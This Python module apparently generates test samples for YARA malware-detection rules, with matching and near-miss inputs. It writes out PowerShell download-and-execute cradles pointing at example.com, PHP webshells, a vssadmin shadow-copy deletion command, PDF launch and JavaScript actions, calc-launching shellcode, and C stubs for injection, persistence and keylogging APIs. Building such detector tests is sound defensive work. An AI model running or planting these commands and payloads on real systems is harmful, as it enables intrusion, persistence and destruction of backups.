"""Test samples for the YARA rules, generated in memory.

Positive samples are synthetic: they contain the byte or text pattern a rule describes, not a
working payload. The shellcode samples are instruction sequences with placeholder arguments,
and the PE samples (built with MinGW-w64 when it is installed) only reference the APIs in code
that never runs.
"""

from __future__ import annotations

import base64
import shutil
import subprocess
import tempfile
from pathlib import Path

# The PEB-walking test shellcode from x64emu (tests/windows/peb_walk.S): finds WinExec and
# ExitProcess through the loader list and export table, then runs "calc.exe".
PEB_WALK = bytes.fromhex(
    "4883ec2865488b042560000000488b4018488b4020488b00488b00488b5820488d1583000000e81f000000488d0d8b"
    "00000031d2ffd0488d1574000000e808000000b92a000000ffd0cc448b433c468b8403880000004901d8458b481845"
    "8b50204901da31c94439c97320418b348a4801de4889d78a063a07750c84c0740f48ffc648ffc7ebeeffc1ebdb31c0"
    "c3458b58244901db410fb70c4b458b581c4901db418b048b4801d8c357696e45786563004578697450726f63657373"
    "0063616c632e6578650090909090909090909090")

# write(1, "hi", 2); exit(3)
HI = bytes.fromhex("b801000000bf01000000488d3513000000ba020000000f05b83c000000bf030000000f05") + b"hi"


def xor_packed(payload: bytes, key: int = 0x5A) -> bytes:
    stub = (bytes.fromhex("488d350f000000") + b"\xb9" + len(payload).to_bytes(4, "little")
            + bytes([0x80, 0x36, key]) + bytes.fromhex("48ffc6ffc975f6"))
    return stub + bytes(b ^ key for b in payload)


def encoded_powershell(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def pdf(catalog_extra: bytes, objects: bytes = b"") -> bytes:
    return (b"%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R " + catalog_extra + b" >> endobj\n"
            b"2 0 obj << /Type /Pages /Kids [] /Count 0 >> endobj\n" + objects + b"\ntrailer << /Root 1 0 R >>\n%%EOF\n")


def rtf(objdata_hex: str) -> bytes:
    return ("{\\rtf1\\ansi{\\object\\objemb{\\*\\objclass Package}\\objw100\\objh100{\\*\\objdata " + objdata_hex + "}}}").encode()


POSITIVE: dict[str, list[tuple[str, bytes]]] = {
    "Shellcode_x64_PEB_Walk_Export_Parsing": [("peb_walk.bin", PEB_WALK)],
    "Shellcode_API_Hashing_ROR13": [
        # lodsb; cmp al,'a'; jl; sub al,0x20; ror edi,13; add edi,eax; ...
        ("hash_loop.bin", bytes.fromhex("31c0ac3c617c022c20c1cf0d01c7e2f0")),
    ],
    "Shellcode_x64_Direct_Syscall_Stub": [
        ("syscall_stub.bin", bytes.fromhex("4c8bd1b8180000000f05c3")),
        ("syscall_stub_mov.bin", bytes.fromhex("4989cab8550000000f05c3")),
    ],
    "Shellcode_x64_XOR_Decoder_Loop": [("xor_packed.bin", xor_packed(HI))],
    "Shellcode_Linux_x64_Reverse_Shell": [
        # syscall number set-up and syscall only: socket, connect, dup2, execve
        ("syscall_sequence.bin", bytes.fromhex("6a29580f056a2a580f056a21580f056a3b580f05")),
        ("syscall_sequence_mov.bin", bytes.fromhex("b8290000000f05b02a0f05b0210f05b83b0000000f05")),
    ],
    "Script_PowerShell_Encoded_Download_Cradle": [
        ("run.bat", f"@echo off\npowershell.exe -NoP -W Hidden -enc {encoded_powershell('IEX (New-Object Net.WebClient).DownloadString(\"http://example.com/a\")')}\n".encode()),
        ("run.cmd", f"pwsh -EncodedCommand {encoded_powershell('Invoke-WebRequest http://example.com/a -OutFile a.exe; Start-Process a.exe')}".encode()),
    ],
    "Script_PowerShell_Download_And_Execute": [
        ("cradle.ps1", b'IEX (New-Object Net.WebClient).DownloadString("http://example.com/a.ps1")\n'),
        ("cradle2.ps1", b"iwr http://example.com/a.ps1 -UseBasicParsing | iex\n"),
        ("cradle_utf16.ps1", 'Invoke-WebRequest -Uri http://example.com/x.exe -OutFile $env:TEMP\\x.exe\nStart-Process $env:TEMP\\x.exe\n'.encode("utf-16-le")),
    ],
    "Script_Hidden_Window_Office_Lolbin_Chain": [
        ("dropper.vbs", b'CreateObject("WScript.Shell").Run "mshta http://example.com/a.hta", 0\n'),
        ("dropper.bat", b"start /b powershell -w hidden -c \"iwr http://example.com/a -o a.exe\"\n"),
    ],
    "Script_PHP_Webshell": [
        ("shell1.php", b"<?php eval(base64_decode($_POST['x'])); ?>"),
        ("shell2.php", b"<?php system($_GET['cmd']); ?>"),
        ("shell3.php", b"<?= assert(str_rot13('...')); ?>"),
    ],
    "Document_PDF_JavaScript_On_Open": [
        ("js.pdf", pdf(b"/OpenAction 3 0 R", b"3 0 obj << /S /JavaScript /JS (app.alert\\('x'\\)) >> endobj")),
        ("aa.pdf", pdf(b"/AA << /O 3 0 R >>", b"3 0 obj << /S /JavaScript /JS <6170702e616c657274> >> endobj")),
    ],
    "Document_PDF_Launch_Action": [
        ("launch.pdf", pdf(b"/OpenAction 3 0 R", b"3 0 obj << /S /Launch /Win << /F (cmd.exe) /P (/c echo x) >> >> endobj")),
    ],
    "Document_RTF_Equation_Editor_Object": [
        ("eqn.rtf", rtf("0105000002000000" + "0b0000004571756174696f6e2e3300" + "00" * 16)),
        ("eqn_clsid.rtf", rtf("d0cf11e0a1b11ae1" + "00" * 32 + "02CE020000000000C000000000000046")),
    ],
    "PE_Shadow_Copy_Deletion_Strings": [
        ("note.txt", b"cmd /c vssadmin.exe delete shadows /all /quiet & wbadmin delete catalog -quiet"),
    ],
}

# Near misses: each looks like a positive but lacks what the rule requires.
NEGATIVE: dict[str, list[tuple[str, bytes]]] = {
    "Shellcode_x64_PEB_Walk_Export_Parsing": [("peb_only.bin", bytes.fromhex("65488b042560000000c3"))],
    "Shellcode_API_Hashing_ROR13": [("ror_only.bin", bytes.fromhex("c1cf0d01c7c3"))],
    "Shellcode_x64_XOR_Decoder_Loop": [("plain.bin", HI)],
    "Shellcode_Linux_x64_Reverse_Shell": [("write_exit.bin", HI), ("no_dup2.bin", bytes.fromhex("6a29580f056a2a580f056a3b580f05"))],
    "Script_PowerShell_Encoded_Download_Cradle": [
        ("benign_enc.bat", f"powershell -enc {encoded_powershell('Get-ChildItem C:/Users | Sort-Object Name')}\n".encode()),
    ],
    "Script_PowerShell_Download_And_Execute": [
        ("download_only.ps1", b"Invoke-WebRequest -Uri https://example.com/data.zip -OutFile data.zip\nExpand-Archive data.zip\n"),
    ],
    "Script_Hidden_Window_Office_Lolbin_Chain": [("visible.bat", b"powershell -File build.ps1 https://example.com\n")],
    "Script_PHP_Webshell": [
        ("benign.php", b"<?php echo htmlspecialchars($_GET['name']); $data = base64_decode($row['blob']); ?>"),
    ],
    "Document_PDF_JavaScript_On_Open": [("plain.pdf", pdf(b"/OpenAction [2 0 R /Fit]"))],
    "Document_PDF_Launch_Action": [("plain.pdf", pdf(b""))],
    "Document_RTF_Equation_Editor_Object": [("package.rtf", rtf("0105000002000000" + "08000000" + "5061636b61676500"))],
    "PE_Shadow_Copy_Deletion_Strings": [("doc.txt", b"vssadmin list shadows")],
}

# MinGW-built PE samples. The interesting calls sit behind a condition that is never true.
PE_SOURCES: dict[str, tuple[str, list[str], list[str]]] = {
    # name: (source, link libraries, rules expected to match)
    "run_key.exe": ("""
#include <windows.h>
int main(int argc, char** argv) {
    if (argc > 1000) {
        HKEY k;
        RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run", 0, KEY_SET_VALUE, &k);
        RegSetValueExA(k, "test", 0, REG_SZ, (const BYTE*)argv[0], 1);
    }
    return 0;
}""", ["-ladvapi32"], ["PE_Persistence_Run_Key"]),
    "download_exec.exe": ("""
#include <windows.h>
#include <urlmon.h>
int main(int argc, char** argv) {
    if (argc > 1000) {
        URLDownloadToFileA(NULL, argv[1], argv[2], 0, NULL);
        WinExec(argv[2], 0);
    }
    return 0;
}""", ["-lurlmon"], ["PE_Download_And_Execute"]),
    "injection.exe": ("""
#include <windows.h>
int main(int argc, char** argv) {
    if (argc > 1000) {
        HANDLE p = OpenProcess(PROCESS_ALL_ACCESS, FALSE, 0);
        void* m = VirtualAllocEx(p, NULL, 16, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
        WriteProcessMemory(p, m, argv[0], 16, NULL);
        CreateRemoteThread(p, NULL, 0, (LPTHREAD_START_ROUTINE)m, NULL, 0, NULL);
    }
    return 0;
}""", [], ["PE_Classic_Process_Injection"]),
    "keys.exe": ("""
#include <windows.h>
int main(int argc, char** argv) {
    if (argc > 1000) {
        char t[64];
        GetWindowTextA(GetForegroundWindow(), t, sizeof t);
        return GetAsyncKeyState(argc);
    }
    return 0;
}""", ["-luser32"], ["PE_Keylogger_APIs"]),
    "hello.exe": ("""
#include <stdio.h>
#include <windows.h>
int main(void) {
    char name[64]; DWORD n = sizeof name;
    GetComputerNameA(name, &n);
    printf("hello from %s\\n", name);
    return 0;
}""", [], []),
}


def build_pe_samples() -> dict[str, tuple[bytes, list[str]]]:
    cc = shutil.which("x86_64-w64-mingw32-gcc")
    if not cc:
        return {}
    out = {}
    with tempfile.TemporaryDirectory() as d:
        for name, (src, libs, expected) in PE_SOURCES.items():
            c = Path(d) / (name + ".c")
            c.write_text(src)
            exe = Path(d) / name
            subprocess.run([cc, "-O1", "-s", str(c), "-o", str(exe), *libs], check=True, capture_output=True)
            out[name] = (exe.read_bytes(), expected)
    return out
